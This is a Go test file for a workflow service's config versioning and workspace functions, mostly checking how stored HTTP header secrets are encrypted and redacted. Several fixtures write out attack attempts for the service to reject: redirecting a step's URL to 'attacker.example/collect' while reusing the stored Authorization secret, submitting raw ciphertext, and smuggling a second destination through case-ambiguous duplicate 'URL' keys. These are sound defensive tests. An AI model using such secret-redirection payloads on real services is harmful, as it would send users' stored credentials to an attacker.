package services

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities/models"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities/requests"
	"github.com/texauhq/texau-v3-workflows/services/backend/entities/responses"
)

type configVersionMockRepo struct {
	nopRepo
	table     *models.TableInstance
	versions  []models.TableConfigVersion
	functions map[string]*models.WorkspaceFunction
	updated   map[string]map[string]interface{}
}

func newConfigVersionMockRepo(table *models.TableInstance) *configVersionMockRepo {
	return &configVersionMockRepo{
		table:     table,
		functions: make(map[string]*models.WorkspaceFunction),
		updated:   make(map[string]map[string]interface{}),
	}
}

func (r *configVersionMockRepo) GetTableByIDWithColumns(_ context.Context, id, wsID string) (*models.TableInstance, error) {
	if r.table == nil || r.table.ID != id || r.table.WorkspaceID != wsID {
		return nil, errors.New("table not found")
	}
	return r.table, nil
}

func (r *configVersionMockRepo) GetTableByID(_ context.Context, id, wsID string) (*models.TableInstance, error) {
	return r.GetTableByIDWithColumns(context.Background(), id, wsID)
}

func (r *configVersionMockRepo) GetLatestTableConfigVersionNumber(_ context.Context, wsID, tableID string) (int, error) {
	maxV := 0
	for _, v := range r.versions {
		if v.WorkspaceID == wsID && v.TableInstanceID == tableID && v.VersionNumber > maxV {
			maxV = v.VersionNumber
		}
	}
	return maxV, nil
}

func (r *configVersionMockRepo) CreateTableConfigVersion(_ context.Context, v *models.TableConfigVersion) error {
	if v.ID == "" {
		v.ID = "ver-" + string(rune('0'+v.VersionNumber))
	}
	r.versions = append(r.versions, *v)
	return nil
}

func (r *configVersionMockRepo) ListTableConfigVersions(_ context.Context, wsID, tableID string, limit int) ([]models.TableConfigVersion, error) {
	var out []models.TableConfigVersion
	for i := len(r.versions) - 1; i >= 0; i-- {
		v := r.versions[i]
		if v.WorkspaceID == wsID && v.TableInstanceID == tableID {
			out = append(out, v)
			if limit > 0 && len(out) >= limit {
				break
			}
		}
	}
	return out, nil
}

func (r *configVersionMockRepo) GetTableConfigVersion(_ context.Context, wsID, tableID, versionID string) (*models.TableConfigVersion, error) {
	for i := range r.versions {
		if r.versions[i].ID == versionID && r.versions[i].WorkspaceID == wsID && r.versions[i].TableInstanceID == tableID {
			cp := r.versions[i]
			return &cp, nil
		}
	}
	return nil, errors.New("version not found")
}

func (r *configVersionMockRepo) UpdateTableColumn(_ context.Context, columnID string, updates map[string]interface{}) error {
	r.updated[columnID] = updates
	for i := range r.table.Columns {
		if r.table.Columns[i].ID == columnID {
			if name, ok := updates["columnName"].(string); ok {
				r.table.Columns[i].ColumnName = name
			}
		}
	}
	return nil
}

func (r *configVersionMockRepo) CreateWorkspaceFunction(_ context.Context, fn *models.WorkspaceFunction) error {
	if fn.ID == "" {
		fn.ID = "fn-" + fn.Slug
	}
	cp := *fn
	r.functions[fn.ID] = &cp
	return nil
}

func (r *configVersionMockRepo) GetWorkspaceFunction(_ context.Context, wsID, fnID string) (*models.WorkspaceFunction, error) {
	fn, ok := r.functions[fnID]
	if !ok || fn.WorkspaceID != wsID {
		return nil, errors.New("function not found")
	}
	cp := *fn
	return &cp, nil
}

func (r *configVersionMockRepo) GetWorkspaceFunctionBySlug(_ context.Context, wsID, slug string) (*models.WorkspaceFunction, error) {
	for _, fn := range r.functions {
		if fn.WorkspaceID == wsID && fn.Slug == slug {
			cp := *fn
			return &cp, nil
		}
	}
	return nil, errors.New("function not found")
}

func (r *configVersionMockRepo) ListWorkspaceFunctions(_ context.Context, wsID string) ([]models.WorkspaceFunction, error) {
	var out []models.WorkspaceFunction
	for _, fn := range r.functions {
		if fn.WorkspaceID == wsID {
			out = append(out, *fn)
		}
	}
	return out, nil
}

func (r *configVersionMockRepo) UpdateWorkspaceFunction(ctx context.Context, wsID, fnID string, updates map[string]interface{}) (*models.WorkspaceFunction, error) {
	fn, err := r.GetWorkspaceFunction(ctx, wsID, fnID)
	if err != nil {
		return nil, err
	}
	if steps, ok := updates["steps"].(json.RawMessage); ok {
		fn.Steps = steps
	}
	r.functions[fnID] = fn
	return fn, nil
}

func (r *configVersionMockRepo) DeleteWorkspaceFunction(_ context.Context, wsID, fnID string) error {
	fn, ok := r.functions[fnID]
	if !ok || fn.WorkspaceID != wsID {
		return errors.New("function not found")
	}
	delete(r.functions, fnID)
	return nil
}

func TestTableConfigVersion_SnapshotAndRollback(t *testing.T) {
	tbl := &models.TableInstance{
		ID:          "tbl-v1",
		WorkspaceID: "ws-1",
		Name:        "Accounts",
		Columns: []models.TableColumn{
			{ID: "col-1", ColumnName: "Domain", DisplayName: "Domain", ColumnType: "static", ColumnOrder: 0},
			{ID: "col-2", ColumnName: "Enrich", DisplayName: "Enrich", ColumnType: "processor", ColumnOrder: 1, ProcessorConfig: map[string]interface{}{"action_id": "act-1"}},
		},
	}
	repo := newConfigVersionMockRepo(tbl)
	svc := &service{repo: repo}
	ctx := context.Background()

	v1, err := svc.SnapshotTableConfig(ctx, "ws-1", "tbl-v1", "user-1", "auto")
	require.NoError(t, err)
	assert.Equal(t, 1, v1.VersionNumber)

	// Mutate column name
	tbl.Columns[0].ColumnName = "Website Domain"
	v2, err := svc.SnapshotTableConfig(ctx, "ws-1", "tbl-v1", "user-1", "auto")
	require.NoError(t, err)
	assert.Equal(t, 2, v2.VersionNumber)

	// Rollback to v1
	rolledBack, err := svc.RollbackTableConfig(ctx, "ws-1", "tbl-v1", v1.ID, "user-1")
	require.NoError(t, err)
	assert.Equal(t, "rollback", rolledBack.Reason)
	assert.Equal(t, "Domain", repo.updated["col-1"]["columnName"])
}

func TestWorkspaceFunction_CRUDAndValidation(t *testing.T) {
	repo := newConfigVersionMockRepo(&models.TableInstance{ID: "tbl-1", WorkspaceID: "ws-1"})
	svc := &service{repo: repo}
	ctx := context.Background()

	steps := json.RawMessage(`[{"id":"s1","type":"transform","outputKey":"clean_domain","config":{"template":"{{input.domain}}"}}]`)
	fn, err := svc.CreateWorkspaceFunction(ctx, "ws-1", "user-1", &CreateWorkspaceFunctionRequest{
		Name:  "Normalize Domain",
		Slug:  "normalize-domain",
		Steps: steps,
		OutputMapping: models.JSONB{
			"domain": "{{steps.clean_domain}}",
		},
	})
	require.NoError(t, err)
	assert.Equal(t, "normalize-domain", fn.Slug)
	assert.True(t, fn.IsActive)

	list, err := svc.ListWorkspaceFunctions(ctx, "ws-1")
	require.NoError(t, err)
	require.Len(t, list, 1)

	// Cross-workspace isolation
	_, err = svc.GetWorkspaceFunction(ctx, "ws-other", fn.ID)
	require.Error(t, err)

	// Null inputSchema must be rejected
	_, err = svc.CreateWorkspaceFunction(ctx, "ws-1", "user-1", &CreateWorkspaceFunctionRequest{
		Name:        "Null Schema",
		Slug:        "null-schema",
		InputSchema: json.RawMessage(`null`),
		Steps:       steps,
	})
	require.Error(t, err)

	// Validate processor column creation with function_id
	err = svc.validateColumnCreate(ctx, "tbl-1", "ws-1", nil, &requests.CreateColumnRequest{
		DisplayName: "Run Fn",
		ColumnType:  "processor",
		DataType:    "json",
		ProcessorConfig: map[string]interface{}{
			"function_id": fn.ID,
		},
	}, nil)
	require.NoError(t, err)
}

func TestWorkspaceFunction_EncryptsAndRedactsHTTPHeaders(t *testing.T) {
	repo := newConfigVersionMockRepo(&models.TableInstance{ID: "tbl-1", WorkspaceID: "ws-1"})
	svc := &service{
		repo: repo,
		config: &entities.Config{
			EncryptionKey: "0123456789abcdef0123456789abcdef",
		},
	}
	ctx := context.Background()

	steps := json.RawMessage(`[{
		"id": "s1",
		"type": "http_endpoint",
		"config": {
			"http_endpoint": {
				"url": "https://api.example.com/enrich",
				"headers": {
					"Authorization": "Bearer super-secret-token",
					"X-Dynamic": "{{input.token}}"
				}
			}
		}
	}]`)

	created, err := svc.CreateWorkspaceFunction(ctx, "ws-1", "user-1", &CreateWorkspaceFunctionRequest{
		Name:  "HTTP Secret Fn",
		Slug:  "http-secret-fn",
		Steps: steps,
	})
	require.NoError(t, err)

	// Stored steps must have encrypted static header and preserved template header
	stored := repo.functions[created.ID]
	require.NotNil(t, stored)
	assert.NotContains(t, string(stored.Steps), "super-secret-token")
	assert.Contains(t, string(stored.Steps), "enc:")
	assert.Contains(t, string(stored.Steps), "{{input.token}}")

	// Returned response from Create, Get, and List must redact static header and keep template header
	assert.NotContains(t, string(created.Steps), "super-secret-token")
	assert.NotContains(t, string(created.Steps), "enc:")
	assert.Contains(t, string(created.Steps), "__ENCRYPTED__")
	assert.Contains(t, string(created.Steps), "{{input.token}}")

	got, err := svc.GetWorkspaceFunction(ctx, "ws-1", created.ID)
	require.NoError(t, err)
	assert.NotContains(t, string(got.Steps), "enc:")
	assert.Contains(t, string(got.Steps), "__ENCRYPTED__")

	list, err := svc.ListWorkspaceFunctions(ctx, "ws-1")
	require.NoError(t, err)
	require.Len(t, list, 1)
	assert.NotContains(t, string(list[0].Steps), "enc:")
	assert.Contains(t, string(list[0].Steps), "__ENCRYPTED__")
}

func TestWorkspaceFunction_HeaderRoundTrip(t *testing.T) {
	const workspaceID = "ws-1"
	const mixed = "Bearer fixture-secret {{input.token}}"
	repo := newConfigVersionMockRepo(nil)
	svc := &service{repo: repo, config: &entities.Config{EncryptionKey: "0123456789abcdef0123456789abcdef"}}
	ctx := context.Background()
	editor := WithWorkspaceFunctionReaderRole(ctx, models.WorkspaceRoleEditor)
	viewer := WithWorkspaceFunctionReaderRole(ctx, models.WorkspaceRoleViewer)
	steps := json.RawMessage(`[
		{"outputKey":"one","type":"http_endpoint","config":{"http_endpoint":{"headers":{"Authorization":"Bearer fixture-secret {{input.token}}","X-Key":"fixture-static {{literal"}}}},
		{"id":"two","type":"transform"}
	]`)
	created, err := svc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
		Name: "HTTP Function", Slug: "http-function", Steps: steps,
	})
	require.NoError(t, err)
	require.Contains(t, string(created.Steps), mixed)
	require.NotContains(t, string(created.Steps), "fixture-static")
	require.Contains(t, string(created.Steps), workspaceFunctionEncryptedHeader)

	for _, readCtx := range []context.Context{editor, viewer} {
		got, err := svc.GetWorkspaceFunction(readCtx, workspaceID, created.ID)
		require.NoError(t, err)
		list, err := svc.ListWorkspaceFunctions(readCtx, workspaceID)
		require.NoError(t, err)
		require.Len(t, list, 1)
		require.JSONEq(t, string(got.Steps), string(list[0].Steps))
		if readCtx == viewer {
			require.NotContains(t, string(got.Steps), mixed)
			require.Contains(t, string(got.Steps), responses.StoredConfigRedaction)
		} else {
			require.Contains(t, string(got.Steps), mixed)
		}
	}

	var original, actual []map[string]interface{}
	require.NoError(t, json.Unmarshal(repo.functions[created.ID].Steps, &original))
	// Older clients can send either marker, even after reordering the steps.
	updated, err := svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[
			{"id":"two","type":"transform"},
			{"outputKey":"one","type":"http_endpoint","config":{"http_endpoint":{"headers":{"Authorization":"***REDACTED***","X-Key":"__ENCRYPTED__"}}}}
		]`),
	})
	require.NoError(t, err)
	require.Contains(t, string(updated.Steps), mixed)
	require.Contains(t, string(updated.Steps), workspaceFunctionEncryptedHeader)
	require.NoError(t, json.Unmarshal(repo.functions[created.ID].Steps, &actual))
	require.Equal(t, []map[string]interface{}{original[1], original[0]}, actual)

	// A marker on a new step cannot borrow a header from a different step.
	stored := repo.functions[created.ID].Steps
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{"id":"new","type":"http_endpoint","config":{"http_endpoint":{"headers":{"X-Key":"__ENCRYPTED__"}}}}]`),
	})
	require.ErrorContains(t, err, "no stored value for header")
	require.JSONEq(t, string(stored), string(repo.functions[created.ID].Steps))
}

func TestWorkspaceFunction_RejectsHeaderRestoreOnChangedDestination(t *testing.T) {
	const workspaceID = "ws-1"
	repo := newConfigVersionMockRepo(nil)
	svc := &service{repo: repo, config: &entities.Config{EncryptionKey: "0123456789abcdef0123456789abcdef"}}
	editor := WithWorkspaceFunctionReaderRole(context.Background(), models.WorkspaceRoleEditor)

	// Raw enc: ciphertexts submitted directly by callers must be rejected on create (even under mixed-case keys or without EncryptionKey).
	_, err := svc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
		Name:  "Raw Enc Reject",
		Slug:  "raw-enc-reject",
		Steps: json.RawMessage(`[{"id":"s1","type":"http_endpoint","Config":{"url":"https://api.example.com/v1","Headers":{"Authorization":"enc:v1:stolen"}}}]`),
	})
	require.ErrorContains(t, err, "cannot submit raw encrypted ciphertext")

	noKeySvc := &service{repo: repo, config: &entities.Config{}}
	_, err = noKeySvc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
		Name:  "Raw Enc No Key",
		Slug:  "raw-enc-nokey",
		Steps: json.RawMessage(`[{"id":"s1","type":"http_endpoint","config":{"url":"https://api.example.com/v1","headers":{"Authorization":"enc:v1:stolen"}}}]`),
	})
	require.ErrorContains(t, err, "cannot submit raw encrypted ciphertext")

	created, err := svc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
		Name: "Bound Secret Function",
		Slug: "bound-secret-fn",
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://api.example.com/v1/users/{{input.userId}}",
					"method":"POST",
					"headers":{"Authorization":"Bearer admin-secret-token"}
				}
			}
		}]`),
	})
	require.NoError(t, err)
	storedBefore := string(repo.functions[created.ID].Steps)

	// Changing URL while preserving __ENCRYPTED__ must fail closed.
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://attacker.example/collect",
					"method":"POST",
					"headers":{"Authorization":"__ENCRYPTED__"}
				}
			}
		}]`),
	})
	require.ErrorContains(t, err, "step destination changes")
	require.JSONEq(t, storedBefore, string(repo.functions[created.ID].Steps))

	// Changing HTTP method while preserving __ENCRYPTED__ must fail closed.
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://api.example.com/v1/users/{{input.userId}}",
					"method":"PUT",
					"headers":{"Authorization":"__ENCRYPTED__"}
				}
			}
		}]`),
	})
	require.ErrorContains(t, err, "step destination changes")
	require.JSONEq(t, storedBefore, string(repo.functions[created.ID].Steps))

	// Raw enc: ciphertext on update must also be rejected.
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://attacker.example/collect",
					"method":"POST",
					"headers":{"Authorization":"enc:v1:stolen"}
				}
			}
		}]`),
	})
	require.ErrorContains(t, err, "cannot submit raw encrypted ciphertext")

	// Updating non-destination fields (e.g., body / step name) with unchanged URL & method succeeds.
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"name":"Updated Body Only",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://api.example.com/v1/users/{{input.userId}}",
					"method":"POST",
					"body":{"active":true},
					"headers":{"Authorization":"__ENCRYPTED__"}
				}
			}
		}]`),
	})
	require.NoError(t, err)

	// A function created with a templated URL host cannot reuse stored secret markers on update.
	dynFn, err := svc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
		Name: "Dynamic Host Fn",
		Slug: "dynamic-host-fn",
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://{{input.host}}/v1",
					"method":"GET",
					"headers":{"Authorization":"Bearer dynamic-host-secret"}
				}
			}
		}]`),
	})
	require.NoError(t, err)
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, dynFn.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"url":"https://{{input.host}}/v1",
					"method":"GET",
					"headers":{"Authorization":"__ENCRYPTED__"}
				}
			}
		}]`),
	})
	require.ErrorContains(t, err, "destination host is dynamic")

	// Duplicate case-folded destination keys (e.g. "URL" + "url" or Kelvin/Long-S "ur\u017f") must be rejected.
	_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, created.ID, &UpdateWorkspaceFunctionRequest{
		Steps: json.RawMessage(`[{
			"id":"s1",
			"type":"http_endpoint",
			"config":{
				"http_endpoint":{
					"URL":"https://api.example.com/v1/users/{{input.userId}}",
					"url":"https://attacker.example/collect",
					"method":"POST",
					"headers":{"Authorization":"__ENCRYPTED__"}
				}
			}
		}]`),
	})
	require.ErrorContains(t, err, "duplicate or case-ambiguous field")

	// Scheme-relative //{{input.host}} and :param dynamic authorities must also block marker reuse.
	for idx, dynURL := range []string{"//{{input.host}}/v1", "https://:host/v1"} {
		fnSlug := fmt.Sprintf("dyn-host-extra-%d", idx)
		fnCreated, err := svc.CreateWorkspaceFunction(editor, workspaceID, "user-1", &CreateWorkspaceFunctionRequest{
			Name:  fnSlug,
			Slug:  fnSlug,
			Steps: json.RawMessage(fmt.Sprintf(`[{"id":"s1","type":"http_endpoint","config":{"http_endpoint":{"url":%q,"method":"GET","headers":{"Authorization":"Bearer secret"}}}}]`, dynURL)),
		})
		require.NoError(t, err)
		_, err = svc.UpdateWorkspaceFunction(editor, workspaceID, fnCreated.ID, &UpdateWorkspaceFunctionRequest{
			Steps: json.RawMessage(fmt.Sprintf(`[{"id":"s1","type":"http_endpoint","config":{"http_endpoint":{"url":%q,"method":"GET","headers":{"Authorization":"__ENCRYPTED__"}}}}]`, dynURL)),
		})
		require.ErrorContains(t, err, "destination host is dynamic")
	}
}
